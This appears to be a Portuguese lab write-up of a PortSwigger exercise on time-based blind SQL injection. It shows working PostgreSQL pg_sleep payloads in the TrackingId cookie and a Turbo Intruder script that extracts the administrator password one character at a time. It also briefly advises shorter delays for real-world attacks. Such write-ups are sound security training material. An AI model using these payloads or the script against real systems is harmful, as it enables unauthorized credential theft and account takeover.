# Lab 15 — Blind SQL injection with time delays and information retrieval

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval
**Categoria:** SQL Injection

## Objetivo
Usar time-based blind SQL injection para descobrir a senha do `administrator` e fazer login, inferindo cada caractere através de atrasos condicionais na resposta.

## Vulnerabilidade
A aplicação não exibe nenhuma diferença visível na resposta (nem conteúdo, nem status HTTP). O banco é PostgreSQL. O cookie `TrackingId` é vulnerável. O oráculo é o tempo de resposta: delay de ~10 segundos = condição verdadeira; resposta imediata = condição falsa.

## Passos para resolver
1. Confirmar time-based SQLi:
   ```
   TrackingId=x';SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--
   ```
   → Resposta demora 10 segundos.
   ```
   TrackingId=x';SELECT CASE WHEN (1=2) THEN pg_sleep(10) ELSE pg_sleep(0) END--
   ```
   → Resposta imediata.

2. Confirmar usuário `administrator`:
   ```
   TrackingId=x';SELECT CASE WHEN (username='administrator') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
   ```
   → Delay de 10 segundos = usuário existe.

3. Determinar comprimento da senha (testar progressivamente):
   ```
   TrackingId=x';SELECT CASE WHEN (username='administrator' AND LENGTH(password)>1) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
   ```
   - `LENGTH(password)>19` → delay (verdadeiro)
   - `LENGTH(password)>20` → sem delay (falso)
   - Conclusão: senha tem 20 caracteres.

4. Extrair senha via Burp Intruder (Cluster bomb):
   - Em "Settings" → Resource pool: defina 1 thread (para não misturar os tempos)
   - Payload set 1: 1 a 20 (posição)
   - Payload set 2: a-z, 0-9 (caracteres)
   - Analise a coluna "Response received" (tempo em ms): respostas com ~10000ms = match.

5. Montar a senha completa e fazer login como `administrator` em `/login`.

## Payload
Extração de caractere (Burp Intruder — Cluster bomb):
```
TrackingId=x';SELECT CASE WHEN (username='administrator' AND SUBSTRING(password,§1§,1)='§a§') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
```

Script para Turbo Intruder (extensão do Burp):
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=1,
                          requestsPerConnection=100,
                          pipeline=False)
    for i in range(1, 21):
        for c in 'abcdefghijklmnopqrstuvwxyz0123456789':
            engine.queue(target.req, [str(i), c])

def handleResponse(req, interesting):
    if req.time > 9:
        table.add(req)
```

## Por que funciona
- Esta técnica é a mais trabalhosa: extrai 1 bit de informação por requisição (delay ou não).
- Para 20 caracteres com 36 possibilidades, são até 720 requisições, cada uma podendo demorar 10 segundos no pior caso.
- O `CASE WHEN` avalia a condição e chama `pg_sleep(10)` se verdadeira ou `pg_sleep(0)` se falsa.
- O delay de 10 segundos é suficientemente longo para distinguir de latência normal de rede (~1-2 segundos).
- Em ambientes reais, delays menores (2-3 segundos) são preferíveis para reduzir o tempo total de ataque.
- O Turbo Intruder é recomendado pois suporta múltiplas threads com controle preciso e permite medir tempo de resposta programaticamente.
